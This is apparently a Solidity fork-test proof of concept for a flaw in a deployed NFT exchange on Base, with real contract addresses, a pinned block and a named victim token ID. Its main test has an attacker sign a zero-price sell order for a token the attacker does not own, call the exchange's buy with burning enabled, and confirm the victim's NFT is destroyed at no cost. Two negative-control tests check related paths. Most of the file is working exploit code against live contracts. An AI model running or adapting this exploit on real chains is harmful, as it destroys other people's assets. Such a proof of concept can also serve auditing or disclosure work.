// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender, address txOrigin) external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function txGasPrice(uint256 newGasPrice) external;
    function addr(uint256 privateKey) external returns (address);
}

interface IExchange {
    struct Order {
        address trader;
        uint8 side;
        address collection;
        uint256 tokenId;
        address paymentToken;
        uint256 price;
        uint256 expirationTime;
        bytes32 merkleRoot;
        uint256 salt;
    }
    function buy(Order calldata sellOrder, bytes calldata sellerSignature, bool burnAfterPurchase) external payable;
    function cancelledOrFilled(bytes32 orderHash) external view returns (bool);
    function domainSeparator() external view returns (bytes32);
}

interface IERC721 {
    function ownerOf(uint256 tokenId) external view returns (address);
    function balanceOf(address owner) external view returns (uint256);
}

contract FantasyBurnFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant EXCHANGE = 0x944477131278F358285e1750c278342BE42DEc35;
    address constant EXECUTION_DELEGATE = 0xEDf7FEd543af7925Aa6417b2e0C91Ba35d64f103;
    address constant FANTASY_CARDS = 0x806aB8Efb6b0Db382A76972AD97Fa830EEd1274E;
    uint256 constant FORK_BLOCK = 77053130;
    uint256 constant VICTIM_TOKEN_ID = 759342;

    bytes32 constant EXCHANGE_RUNTIME_KECCAK = 0xacfd71fad5ba762fa895ba4a07d3c5b63f1ea0d38204854ef751c84aaac82ad6;
    bytes32 constant DELEGATE_RUNTIME_KECCAK = 0x7593335474af56be37233fc14dc174e8d64e955acd397889452c5adffa4c98a0;
    bytes32 constant CARDS_RUNTIME_KECCAK = 0x2559960c23eb27af7a368f602a722c3b8d8c75c1db3516fd37845e5af178d8e0;

    bytes32 constant ORDER_TYPEHASH =
        keccak256("Order(address trader,uint8 side,address collection,uint256 tokenId,address paymentToken,uint256 price,uint256 expirationTime,bytes32 merkleRoot,uint256 salt)");


    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), FORK_BLOCK);
    }

    function _order(address attacker, uint256 tokenId, uint256 salt) internal view returns (IExchange.Order memory) {
        return IExchange.Order({
            trader: attacker, side: 1, collection: FANTASY_CARDS, tokenId: tokenId,
            paymentToken: address(0), price: 0, expirationTime: block.timestamp + 1 days,
            merkleRoot: bytes32(0), salt: salt
        });
    }

    function _hash(IExchange.Order memory o) internal pure returns (bytes32) {
        return keccak256(abi.encode(ORDER_TYPEHASH, o.trader, o.side, o.collection, o.tokenId, o.paymentToken, o.price, o.expirationTime, o.merkleRoot, o.salt));
    }

    function testFreshPin_BurnStillLive() public {
        require(keccak256(EXCHANGE.code) == EXCHANGE_RUNTIME_KECCAK, "exchange codehash");
        require(keccak256(EXECUTION_DELEGATE.code) == DELEGATE_RUNTIME_KECCAK, "delegate codehash");
        require(keccak256(FANTASY_CARDS.code) == CARDS_RUNTIME_KECCAK, "cards codehash");
        uint256 pk = uint256(keccak256("EX333_FORK_TEST_ONLY"));
        address attacker = vm.addr(pk);
        vm.deal(attacker, 1 ether);
        vm.txGasPrice(0);
        address victimOwner = IERC721(FANTASY_CARDS).ownerOf(VICTIM_TOKEN_ID);
        uint256 beforeBal = IERC721(FANTASY_CARDS).balanceOf(victimOwner);
        IExchange.Order memory o = _order(attacker, VICTIM_TOKEN_ID, 200001);
        bytes32 oh = _hash(o);
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", IExchange(EXCHANGE).domainSeparator(), oh));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        require(!IExchange(EXCHANGE).cancelledOrFilled(oh), "order hash already filled");
        vm.prank(attacker, attacker);
        IExchange(EXCHANGE).buy(o, sig, true);
        (bool ok,) = FANTASY_CARDS.staticcall(abi.encodeWithSelector(IERC721.ownerOf.selector, VICTIM_TOKEN_ID));
        require(!ok, "NFT still exists after burn");
        require(IERC721(FANTASY_CARDS).balanceOf(victimOwner) == beforeBal - 1, "victim balance not reduced");
        require(attacker.balance == 1 ether, "attacker paid ETH");
        require(IExchange(EXCHANGE).cancelledOrFilled(oh), "order not marked filled");
    }

    function testNegativeControl_NonBurnTransferReverts() public {
        uint256 pk = uint256(keccak256("EX333_FORK_TEST_ONLY"));
        address attacker = vm.addr(pk);
        vm.deal(attacker, 1 ether);
        IExchange.Order memory o = _order(attacker, VICTIM_TOKEN_ID, 200002);
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", IExchange(EXCHANGE).domainSeparator(), _hash(o)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker, attacker);
        (bool ok,) = EXCHANGE.call(abi.encodeWithSelector(IExchange.buy.selector, o, sig, false));
        require(!ok, "non-burn transfer path unexpectedly succeeded");
    }

    function testNegativeControl_BurnNonexistentReverts() public {
        uint256 pk = uint256(keccak256("EX333_FORK_TEST_ONLY"));
        address attacker = vm.addr(pk);
        vm.deal(attacker, 1 ether);
        IExchange.Order memory o = _order(attacker, 999999999, 200003);
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", IExchange(EXCHANGE).domainSeparator(), _hash(o)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker, attacker);
        (bool ok,) = EXCHANGE.call(abi.encodeWithSelector(IExchange.buy.selector, o, sig, true));
        require(!ok, "burn of nonexistent token did not revert");
    }
}
